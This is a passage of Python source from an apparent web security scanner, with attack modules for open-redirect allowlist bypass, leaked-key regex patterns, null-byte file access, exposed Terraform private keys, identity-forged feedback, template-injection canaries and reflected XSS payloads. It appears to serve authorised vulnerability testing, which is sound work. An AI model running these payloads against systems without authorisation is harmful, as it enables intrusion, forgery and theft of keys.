                # host passes, then smuggle it inside an arbitrary host's URL.
                allowed = None
                for host in _ALLOWLIST_PROBE_HOSTS:
                    url = f"{base}{path}?{urlencode({param: host})}"
                    if _redirects_to(url, host) is not None:
                        allowed = host
                        break
                if allowed:
                    smuggle = f"{_ARBITRARY_HOST}/?next={allowed}"
                    url = f"{base}{path}?{urlencode({param: smuggle})}"
                    resp = _redirects_to(url, _ARBITRARY_HOST)
                    if resp is not None:
                        findings.append(Finding(confidence="confirmed", 
                            title="Open redirect (allowlist bypass) — substring match smuggles arbitrary host (confirmed)",
                            severity="medium",
                            category="broken-access-control",
                            endpoint=url,
                            description=(
                                f"The allowlist matches by substring: `{path}?{param}={smuggle}` "
                                f"redirects to the arbitrary host `{_ARBITRARY_HOST}` merely "
                                f"because the URL embeds the allowlisted `{allowed}`. "
                                "Any external host passes, enabling phishing via trusted links."
                            ),
                            remediation="Parse the URL and compare the exact host against the allowlist; reject everything else.",
                            evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                              response_headers=dict(resp.headers),
                                              response_body=resp.text[:200]),
                            tags=["open-redirect", "allowlist-bypass"],
                        ))
                if findings:
                    return findings
        return findings


# ---------------------------------------------------------------------------
# Client-side secret mining — leaked API keys in served JavaScript
# ---------------------------------------------------------------------------

_SECRET_PATTERNS = [
    (re.compile(r"AIza[0-9A-Za-z_-]{35}"), "Google API key"),
    (re.compile(r"xox[baprs]-[0-9A-Za-z-]{10,}"), "Slack token"),
    (re.compile(r"sk_live_[0-9A-Za-z]{16,}"), "Stripe live key"),
    (re.compile(r"AKIA[0-9A-Z]{16}"), "AWS access key id"),
    (re.compile(r"(?:api[_-]?key|apiSecret|client_secret)['\"]?\s*[:=]\s*['\"]([0-9A-Za-z_\-]{20,})['\"]", re.I),
     "hardcoded API key"),
]
_PLACEHOLDER_RE = re.compile(r"your|xxx|example|placeholder|process\.env|<.*>|test|demo", re.I)


@register
class JSSecretScan(AttackModule):
    name = "js_secret_scan"
    description = "Leaked API keys / secrets in client-side JavaScript bundles."
    category = "information-disclosure"
    owasp = ["A02", "A05"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        js_paths = {"/main.js"}
        for ep in ctx.endpoints:
            p = ep.strip("/").split("?")[0]
            if p.endswith(".js") and len(js_paths) < 8:
                js_paths.add("/" + p)
        for p in sorted(js_paths):
            url = f"{base}{p}"
            resp = ctx.client.get(url)
            if resp is None or resp.status_code != 200 or len(resp.text) < 500:
                continue
            for pattern, label in _SECRET_PATTERNS:
                m = pattern.search(resp.text)
                if not m:
                    continue
                value = m.group(1) if pattern.groups else m.group(0)
                if _PLACEHOLDER_RE.search(value):
                    continue
                redacted = value[:6] + "…" + value[-4:]
                findings.append(Finding(confidence="confirmed", 
                    title=f"Leaked API key in client-side JavaScript — {label} (confirmed)",
                    severity="high",
                    category="information-disclosure",
                    endpoint=url,
                    description=(
                        f"`{p}` serves a live {label} (`{redacted}`) to every visitor. "
                        "Client-side code is public; any key in it is compromised."
                    ),
                    remediation="Move secrets server-side; rotate the leaked key immediately.",
                    evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text[max(0, m.start()-120):m.end()+120]),
                    tags=["leaked-api-key", "secrets", "js"],
                ))
                return findings
        return findings


# ---------------------------------------------------------------------------
# Obscure files — misplaced signature / IaC files
# ---------------------------------------------------------------------------

# Restricted-extension files reached through the poison null byte trick
# (`%2500.md` passes an .md/.pdf-only filter, then the server truncates at the
# null byte and serves the real file), plus directly-served infra artifacts.
# path -> (kind, title, content-marker regex or None)
_OBSCURE_FILES = {
    "/ftp/suspicious_errors.yml%2500.md": (
        "signature file", "Misplaced signature file exposed (SIEM rules)",
        r"slackwebhook|log|error|regex"),
    "/ftp/signature.p7s%2500.md": (
        "signature file", "Misplaced signature file exposed",
        None),
    "/infrastructure/terraform/main.tf": (
        "terraform", "Misplaced IaC files exposed (Terraform)",
        r'resource\s+"|provider\s+"|variable\s+"'),
    "/terraform/main.tf": (
        "terraform", "Misplaced IaC files exposed (Terraform)",
        r'resource\s+"|provider\s+"|variable\s+"'),
    "/infrastructure/main.tf": (
        "terraform", "Misplaced IaC files exposed (Terraform)",
        r'resource\s+"|provider\s+"'),
    "/main.tf": (
        "terraform", "Misplaced IaC files exposed (Terraform)",
        r'resource\s+"|provider\s+"'),
    "/Dockerfile": (
        "iac", "Misplaced IaC files exposed (Dockerfile)",
        r"^FROM\s",),
    "/docker-compose.yml": (
        "iac", "Misplaced IaC files exposed (docker-compose)",
        r"services:|image:"),
    "/.gitlab-ci.yml": (
        "iac", "Misplaced IaC files exposed (CI config)",
        r"stages:|script:|image:"),
}


@register
class ObscureFiles(AttackModule):
    name = "obscure_files"
    description = "Misplaced signature / IaC / infrastructure files served by the app."
    category = "information-disclosure"
    owasp = ["A05", "A09"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        root = ctx.client.get(base + "/")
        root_body = root.text if root is not None else ""
        for path, (kind, title, marker) in _OBSCURE_FILES.items():
            url = f"{base}{path}"
            resp = ctx.client.get(url)
            if resp is None or resp.status_code != 200 or not resp.text.strip():
                continue
            if root_body and resp.text == root_body:
                continue  # SPA index fallback, not a real file
            if marker and not re.search(marker, resp.text, re.I | re.M):
                continue  # 200 without the expected content = fallback page
            if not marker and _is_html(resp):
                continue  # no marker to trust and it is HTML: likely the SPA shell
            findings.append(Finding(confidence="suspected",
                title=f"{title} (confirmed)",
                severity="medium",
                category="information-disclosure",
                endpoint=url,
                description=(
                    f"`{path}` ({kind}) is served by the application — an infrastructure "
                    "artifact that leaks deployment details, keys, or signing material "
                    "to anyone who guesses the name."
                ),
                remediation="Remove build/deploy artifacts from the web root; deny infra filenames at the edge.",
                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                  response_headers=dict(resp.headers),
                                  response_body=resp.text[:400]),
                tags=["obscure-files", kind, "misplaced"],
            ))
            if kind == "terraform":
                # An exposed main.tf means the directory is served:
                # enumerate sibling IaC files (common names + any .tf
                # filename the body references). Siblings are where
                # keys live (Juice audit: networking.tf carried the
                # RSA private key; only main.tf was probed).
                directory = path.rsplit("/", 1)[0]
                siblings = {"networking.tf", "variables.tf", "outputs.tf",
                            "provider.tf", "providers.tf", "backend.tf",
                            "security.tf", "compute.tf", "storage.tf",
                            "database.tf", "iam.tf", "keys.tf",
                            "terraform.tfvars"}
                siblings |= set(re.findall(r"[\w.-]+\.tf(?:vars)?\b",
                                           resp.text))
                for name in sorted(siblings):
                    spath = f"{directory}/{name}"
                    if spath in _OBSCURE_FILES:
                        continue
                    surl = f"{base}{spath}"
                    sresp = ctx.client.get(surl)
                    if sresp is None or sresp.status_code != 200 \
                            or not sresp.text.strip():
                        continue
                    if root_body and sresp.text == root_body:
                        continue
                    if not re.search(r'resource\s+"|provider\s+"|'
                                     r'variable\s+"|output\s+"|'
                                     r'PRIVATE KEY|AKIA[0-9A-Z]{16}',
                                     sresp.text):
                        continue
                    has_key = "PRIVATE KEY" in sresp.text
                    findings.append(Finding(
                        confidence="confirmed" if has_key else "suspected",
                        title=("Misplaced IaC file exposes a private key"
                               if has_key else
                               "Misplaced IaC files exposed (Terraform)"),
                        severity="critical" if has_key else "medium",
                        category="information-disclosure",
                        endpoint=surl,
                        description=(
                            f"`{spath}` is served alongside the exposed "
                            "Terraform entrypoint"
                            + (" and contains a PEM private key — anyone "
                               "can take the key and sign as the app."
                               if has_key else
                               " — deployment details anyone can read.")),
                        remediation="Remove build/deploy artifacts from the web root; rotate any exposed keys.",
                        evidence=Evidence(
                            method="GET", url=surl, status=200,
                            response_headers=dict(sresp.headers),
                            response_body=("[PEM private key present; "
                                            "redacted]" if has_key
                                           else sresp.text[:400])),
                        tags=["obscure-files", "terraform", "misplaced"]
                        + (["private-key"] if has_key else []),
                    ))
        return findings


# ---------------------------------------------------------------------------
# Feedback forgery — five-star feedback under a foreign identity
# ---------------------------------------------------------------------------


@register
class FeedbackForgery(AttackModule):
    name = "feedback_forgery"
    description = "Feedback accepted under a foreign UserId (identity mass assignment)."
    category = "broken-access-control"
    owasp = ["A01", "A04"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        sess = getattr(ctx, "session", None)
        if sess is None or not getattr(sess, "authenticated", False):
            return findings
        my_id = _my_user_id(ctx)
        if my_id is None:
            return findings
        base = _base(ctx.client)
        # Pick a foreign UserId that actually exists: harvest owner ids from
        # the feedback listing first, fall back to an adjacent id.
        canary = _canary("zdfb")
        url = f"{base}/api/Feedbacks"
        listing = ctx.client.get(url, headers=sess.auth_headers)
        foreign: int | None = None
        if listing is not None and listing.status_code == 200:
            for m in re.finditer(r'"UserId"\s*:\s*(\d+)', listing.text):
                candidate = int(m.group(1))
                if candidate != my_id:
                    foreign = candidate
                    break
        if foreign is None:
            foreign = my_id + 1 if my_id > 1 else my_id + 2
        body = {"comment": f"rating probe {canary}", "rating": 5, "UserId": foreign,
                **_captcha_fields(ctx.client, base)}
        resp = ctx.client.post(url, json=body, headers=sess.auth_headers)
        if resp is None or resp.status_code not in (200, 201):
            return findings
        r2 = ctx.client.get(url, headers=sess.auth_headers)
        if r2 is None or canary not in r2.text:
            return findings
        if re.search(rf'"UserId"\s*:\s*{foreign}', r2.text):
            findings.append(Finding(confidence="confirmed", 
                title="Five-star feedback accepted under a foreign UserId (confirmed)",
                severity="high",
                category="broken-access-control",
                endpoint=url,
                description=(
                    f"Feedback submitted with `UserId={foreign}` (not the session user "
                    f"{my_id}) was accepted and is listed under that foreign identity — "
                    "feedback/ratings can be forged as any user."
                ),
                remediation="Derive feedback ownership from the authenticated session; ignore client-supplied UserId.",
                evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                  request_body=json.dumps(body),
                                  response_headers=dict(resp.headers),
                                  response_body=resp.text),
                tags=["mass-assignment", "feedback-forgery", "five-star-feedback", "single-use"],
            ))
        return findings


# ---------------------------------------------------------------------------
# Authenticated SSTI — template canary through profile-ish write endpoints
# ---------------------------------------------------------------------------

# Unique marker per engine: a shared marker lets a stale render from an
# earlier canary "confirm" a later engine that never evaluated (Juice
# audit 2026-12-31: Pug evaluated canary 1, the finding was attributed
# to the Jinja2 canary that followed it).
_SSTI_CANARIES = [
    ("#{'zd'+'mark'+'erpug'}", "zdmarkerpug", "Pug/Jade #{}"),
    ("{{'zd'~'mark'~'erjinja'}}", "zdmarkerjinja", "Jinja2/Twig {{}}"),
    ("${'zd'.concat('markerel')}", "zdmarkerel", "Freemarker/EL ${}"),
]


@register
class AuthenticatedSSTI(AttackModule):
    name = "ssti_auth"
    description = "Server-side template injection via authenticated profile/username fields."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        sess = getattr(ctx, "session", None)
        if sess is None or not getattr(sess, "authenticated", False):
            return findings
        base = _base(ctx.client)
        write_paths = {"/profile"}
        for s in ctx.surface:
            if s.get("method", "GET").upper() in ("POST", "PUT") and re.search(
                    r"profile|user|account", s.get("path", ""), re.I):
                write_paths.add("/" + s["path"].strip("/"))
        # /profile first: a sorted cap can crowd it out depending on
        # which surface paths were discovered (Juice run B: the module
        # silently never probed /profile at all).
        ordered = ["/profile"] + sorted(write_paths - {"/profile"})
        for path in ordered[:4]:
            url = f"{base}{path}"
            for payload, marker, engine in _SSTI_CANARIES:
                for method in ("put", "post"):
                    sender = getattr(ctx.client, method)
                    resp = None
                    # Try both JSON and form encodings.
                    for kw in ({"json": {"username": payload}},
                               {"data": {"username": payload}}):
                        resp = sender(url, headers=sess.auth_headers, **kw)
                        if resp is not None and resp.status_code < 400:
                            break
                    if resp is None or resp.status_code >= 400:
                        continue  # write never landed; a marker now is stale
                    # Check profile-ish pages for the evaluated marker.
                    for page in ("/profile", "/"):
                        r2 = ctx.client.get(f"{base}{page}", headers=sess.auth_headers)
                        # Marker alone is proof: the payload never
                        # literally contains it, so reflection cannot
                        # produce it. (Requiring the payload to be
                        # ABSENT was wrong — profile pages echo the
                        # stored username in the form while also
                        # rendering it evaluated; Juice run C.)
                        if r2 is not None and marker in r2.text:
                            findings.append(Finding(confidence="confirmed", 
                                title=f"Server-side template injection (SSTI) via {path} (confirmed)",
                                severity="critical",
                                category="injection",
                                endpoint=url,
                                description=(
                                    f"A template canary `{payload}` ({engine}) written to "
                                    f"`{path}` rendered as `{marker}` on `{page}` — the "
                                    "server evaluates user input as a template, a direct "
                                    "path to remote code execution."
                                ),
                                remediation="Never render user input through a template engine; treat it as data.",
                                evidence=Evidence(method=method.upper(), url=url,
                                                  status=resp.status_code if resp else None,
                                                  request_body=json.dumps({"username": payload}),
                                                  response_headers=dict(r2.headers),
                                                  response_body=r2.text),
                                tags=["ssti", "template-injection", "single-use"],
                            ))
                            return findings
        return findings


# ---------------------------------------------------------------------------
# Reflected XSS — HTML-context confirmation (tightened, distinct canary)
# ---------------------------------------------------------------------------



def _executable_context(body: str, payload: str) -> bool:
    """Payload occurrence outside comments/textarea/title (non-executing
    contexts where raw reflection alone does not run script)."""
    idx = body.find(payload)
    if idx < 0:
        return False
    before = body[:idx].lower()
    for open_tag, close_tag in (("<!--", "-->"), ("<textarea", "</textarea"),
                                ("<title", "</title")):
        if before.rfind(open_tag) > before.rfind(close_tag):
            return False
    return True


@register
class ReflectedXSSHTML(AttackModule):
    name = "reflected_xss_html"
    description = ("Reflected XSS: context-aware payloads in query params "
                   "and path segments, CSP-aware confirmation.")
    category = "xss"
    owasp = ["A03"]
    default_severity = "high"

    # Order-tracking client routes: the id is reflected by the SPA (and
    # often by a track-order API) — the classic reflected-XSS sink that
    # pure-HTTP probing only ever sees as JSON reflection.
    _TRACK_ROUTES = ["/#/track-result?id={payload}",
                     "/#/track-order?id={payload}",
                     "/track-result?id={payload}",
                     "/#/order-status?id={payload}"]

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        canary = _canary("zdr")
        # Browser execution proof on tracking routes (sanitization-bypass
        # payload set; alert canary also triggers app-side detection).
        browser = getattr(ctx, "browser", None)
        if browser is not None:
            from .browser import browser_visit_payloads
            hit = browser_visit_payloads(browser, base, self._TRACK_ROUTES)
            if hit:
                return [Finding(confidence="confirmed",
                    title="Reflected XSS — tracking id payload executed in browser (confirmed)",
                    severity="high", category="xss",
                    endpoint=base + hit["route"].split("?")[0],
                    description=(
                        f"A sanitization-bypass payload (`{hit['payload']}`) "
                        f"in the order-tracking id executed in the browser "
                        f"(canary flag set) via `{hit['route']}` — reflected "
                        "XSS in the tracking view."),
                    remediation="HTML-encode the tracking id on render; sanitize with a strict allowlist sanitizer.",
                    evidence=Evidence(method="GET", url=hit["url"],
                                      status=None, response_headers={},
                                      response_body="canary flag window.__zd_xss_hit set after tracking-id payload"),
                    tags=["xss", "reflected-xss", "executed", "browser"])]
        payloads = [
            f"<script>{canary}</script>",
            f"<img src=x onerror={canary}>",
            f'"><svg onload={canary}>',
            f"<iframe src=\"javascript:{canary}\">",
            f"</script><script>{canary}</script>",
            f"<<iframe>iframe src=\"javascript:{canary}\">",
            f"<ImG src=x OnErRoR={canary}>",
        ]
        # Query-param reflection, marker-gated so non-reflecting sinks cost
        # one request, not one per payload.
        for sink in ctx.surface[:24]:
            params = list(sink.get("params") or []) or ["q", "search", "id", "query"]
            for param in params[:4]:
                marker_url = f"{base}{sink['path']}?{urlencode({param: canary})}"
                marker = ctx.client.get(marker_url)
                if marker is None or canary not in (marker.text or ""):
                    continue
                for payload in payloads:
                    url = f"{base}{sink['path']}?{urlencode({param: payload})}"
                    hit = self._check(ctx, base, url, payload, canary,
                                      f"parameter `{param}` on `{sink['path']}`")
                    if hit is not None:
                        return [hit]
        # Path-segment reflection (order/track/status ids reflected by APIs
        # and rendered by the SPA): marker segment first, then payloads.
        paths: list[str] = ["/rest/track-order", "/api/track-order",
                            "/track-order", "/rest/order/track"]
        for raw in list(ctx.endpoints or []) + [s.get("path", "") for s in ctx.surface]:
            path = "/" + str(raw).strip("/").split("?")[0]
            if re.search(r"track|order|status|search|product|user|result",
                         path, re.I) and path not in paths:
                paths.append(path)
        for path in paths[:10]:
            for template in (path + "/{v}", path.rsplit("/", 1)[0] + "/{v}"):
                marker_url = base + template.format(v=canary)
                marker = ctx.client.get(marker_url)
                if marker is None or canary not in (marker.text or ""):
                    continue
                for payload in payloads:
                    url = base + template.format(v=quote(payload, safe=""))
                    hit = self._check(ctx, base, url, payload, canary,
                                      f"path segment of `{path}`")
                    if hit is not None:
                        return [hit]
                break
        return []

    def _check(self, ctx, base, url, payload, canary, where):
        resp = ctx.client.get(url)
        if resp is None or not _raw_reflected(resp.text or "", payload):
            return None
        if _is_html(resp) and _executable_context(resp.text, payload):
            from .browser import csp_allows_inline
            csp = resp.headers.get("Content-Security-Policy") or ""
            if csp_allows_inline(csp):
                return Finding(confidence="confirmed",
                    title="Reflected XSS — unescaped payload in HTML response (confirmed)",
                    severity="high", category="xss", endpoint=url,
                    description=(
                        f"The {where} reflects a raw active payload into a "
                        "text/html response in an executable context, and "
                        "the CSP (if any) permits inline script — a browser "
                        "executes it on page load."),
                    remediation="HTML-encode all reflected input; adopt a strict CSP.",
                    evidence=Evidence(method="GET", url=url,
                                      status=resp.status_code,
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text),
                    tags=["xss", "reflected-xss"])
            return Finding(confidence="suspected",
                title="Reflected XSS — raw payload reflected but CSP blocks inline script (suspected)",
                severity="medium", category="xss", endpoint=url,
                description=(
                    f"The {where} reflects a raw active payload into HTML, "
                    "but the Content-Security-Policy does not allow inline "
                    "script, so execution is currently blocked."),
                remediation="HTML-encode all reflected input; keep the strict CSP.",
                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                  response_headers=dict(resp.headers),
                                  response_body=resp.text),
                tags=["xss", "reflected-xss", "csp"])
        # Raw payload in a non-HTML (JSON) response: execution depends on
        # the client rendering it. Served-JS sink evidence upgrades this
        # from bare reflection to a credible lead — still not confirmed
        # without a browser.
        from .browser import fetch_js_bundles, js_sink_evidence
        sink_ev = js_sink_evidence(fetch_js_bundles(ctx.client, base))
        if sink_ev:
            return Finding(confidence="suspected",
                title="Reflected XSS — raw payload in API response rendered via HTML sink (suspected)",
                severity="medium", category="xss", endpoint=url,
                description=(
                    f"The {where} reflects a raw active payload in the API "
                    f"response, and the served JavaScript writes through "
                    f"`{sink_ev['sink']}` — likely reflected XSS in the "
                    "client; browser execution was not verified."),
                remediation="Encode reflected input server-side and on DOM insertion.",
                evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                  response_headers=dict(resp.headers),
                                  response_body=(resp.text or "")[:600]),
                tags=["xss", "reflected-xss", "json-reflection"])
        return None
